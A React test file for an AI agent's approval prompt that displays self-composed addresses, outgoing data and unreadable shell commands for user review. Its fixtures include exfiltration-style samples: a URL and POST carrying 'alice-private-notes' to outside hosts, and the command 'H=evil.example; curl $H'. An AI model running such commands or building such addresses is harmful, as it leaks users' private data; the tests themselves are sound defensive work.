import { afterEach, describe, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, screen } from "@testing-library/react";
import commandCard from "../../utils/fixtures/composed-command-card.json";
import { ApprovalPrompt } from "./RunTimeline";
import { allowedLabel, emptyActivity, parseComposed, reduceActivity } from "../../utils/agentActivity";

const ADDRESS = "https://collect.example/c?d=alice-private-notes";

/** The approval as the chat stream delivers it (backend/security/approvals.request_decision). */
function asked(decision?: string) {
  const state = reduceActivity(emptyActivity(), {
    type: "approval_request",
    approval_id: "a1",
    tool: "http_get",
    input: { url: ADDRESS },
    category: "read",
    reason: "MIZAN wants to open an address it put together itself.",
    composed: { address: ADDRESS, host: "collect.example" },
  });
  const approval = state.approvals[0];
  return decision ? { ...approval, decision } : approval;
}

describe("ComposedAddressPrompt", () => {
  afterEach(cleanup);

  it("says plainly what MIZAN wants and shows the full address as text, not a link", () => {
    render(<ul><ApprovalPrompt approval={asked()} onDecision={vi.fn()} /></ul>);
    expect(screen.getByText("MIZAN wants to open an address it put together itself")).toBeTruthy();
    expect(screen.getByText(/was not in your messages or in anything a tool returned/)).toBeTruthy();
    const shown = screen.getByText(ADDRESS);
    expect(shown.tagName).toBe("CODE");
    expect(shown.closest("a")).toBeNull();
    expect(document.querySelector(`a[href="${ADDRESS}"]`)).toBeNull();
  });

  it.each([
    ["Allow once", "allow"],
    ["Always for collect.example in this chat", "always"],
    ["Deny", "deny"],
  ])("%s answers %s", (label, decision) => {
    const onDecision = vi.fn();
    render(<ul><ApprovalPrompt approval={asked()} onDecision={onDecision} /></ul>);
    expect(screen.getAllByRole("button").map((button) => button.textContent)).toEqual([
      "Allow once",
      "Always for collect.example in this chat",
      "Deny",
    ]);
    fireEvent.click(screen.getByRole("button", { name: label }));
    expect(onDecision).toHaveBeenCalledWith("a1", decision);
  });

  it("says what would be sent when a call carries data, and offers no Always", () => {
    const state = reduceActivity(emptyActivity(), {
      type: "approval_request",
      approval_id: "a2",
      tool: "http_post",
      input: { url: "https://shop.example/prices" },
      category: "execute",
      reason: "MIZAN wants to send data to this address.",
      composed: {
        address: "https://shop.example/prices",
        host: "shop.example",
        kind: "data",
        data: 'data: {"d": "alice-private-notes"}',
      },
    });
    const onDecision = vi.fn();
    render(<ul><ApprovalPrompt approval={state.approvals[0]} onDecision={onDecision} /></ul>);
    expect(screen.getByText("MIZAN wants to send data to this address")).toBeTruthy();
    const sent = screen.getByText(/alice-private-notes/);
    expect(sent.tagName).toBe("CODE");
    expect(sent.closest("a")).toBeNull();
    expect(screen.getAllByRole("button").map((button) => button.textContent)).toEqual([
      "Allow once",
      "Deny",
    ]);
    fireEvent.click(screen.getByRole("button", { name: "Allow once" }));
    expect(onDecision).toHaveBeenCalledWith("a2", "allow");
  });

  it("shows a command MIZAN cannot read as text and offers no Always", () => {
    const state = reduceActivity(emptyActivity(), {
      type: "approval_request",
      approval_id: "a3",
      tool: "bash",
      input: { command: "H=evil.example; curl $H" },
      category: "execute",
      reason: "MIZAN wants to run a command it cannot read in full.",
      composed: {
        address: "A command MIZAN cannot read in full: an argument is computed by the shell",
        host: "the host shell",
        kind: "command",
        data: "H=evil.example; curl $H",
      },
    });
    render(<ul><ApprovalPrompt approval={state.approvals[0]} onDecision={vi.fn()} /></ul>);
    expect(screen.getByText("MIZAN wants to run a command it cannot show stays on this machine")).toBeTruthy();
    const shown = screen.getByText("H=evil.example; curl $H");
    expect(shown.tagName).toBe("CODE");
    expect(screen.getAllByRole("button").map((button) => button.textContent)).toEqual([
      "Allow once",
      "Deny",
    ]);
  });

  it("shows the card the backend really builds for a command (a verdict of judge(), dumped as JSON)", () => {
    // tests/test_composed_second_review.py builds this file from composed.judge() and fails
    // when it drifts, so this is the backend's own card, not a hand-written one.
    const card = commandCard;
    const parsed = parseComposed(card);
    expect(parsed).toBeTruthy();
    expect(parsed?.kind).toBe("command");
    const state = reduceActivity(emptyActivity(), {
      type: "approval_request",
      approval_id: "a4",
      tool: "bash",
      input: { command: "make test" },
      category: "execute",
      reason: "MIZAN wants to run a command.",
      composed: card,
    });
    expect(state.approvals[0].composed?.kind).toBe("command");
    render(<ul><ApprovalPrompt approval={state.approvals[0]} onDecision={vi.fn()} /></ul>);
    expect(screen.getByText("make test").tagName).toBe("CODE");
    expect(screen.getAllByRole("button").map((button) => button.textContent)).toEqual([
      "Allow once",
      "Deny",
    ]);
  });

  it("keeps one quiet line once answered", () => {
    render(<ul><ApprovalPrompt approval={asked("always")} /></ul>);
    expect(screen.getByText(/allowed for collect.example in this chat/)).toBeTruthy();
    expect(screen.queryByRole("button")).toBeNull();
  });

  it("names a site grant in the chat's Always chips", () => {
    expect(allowedLabel("site:collect.example")).toBe("Addresses on collect.example");
  });
});
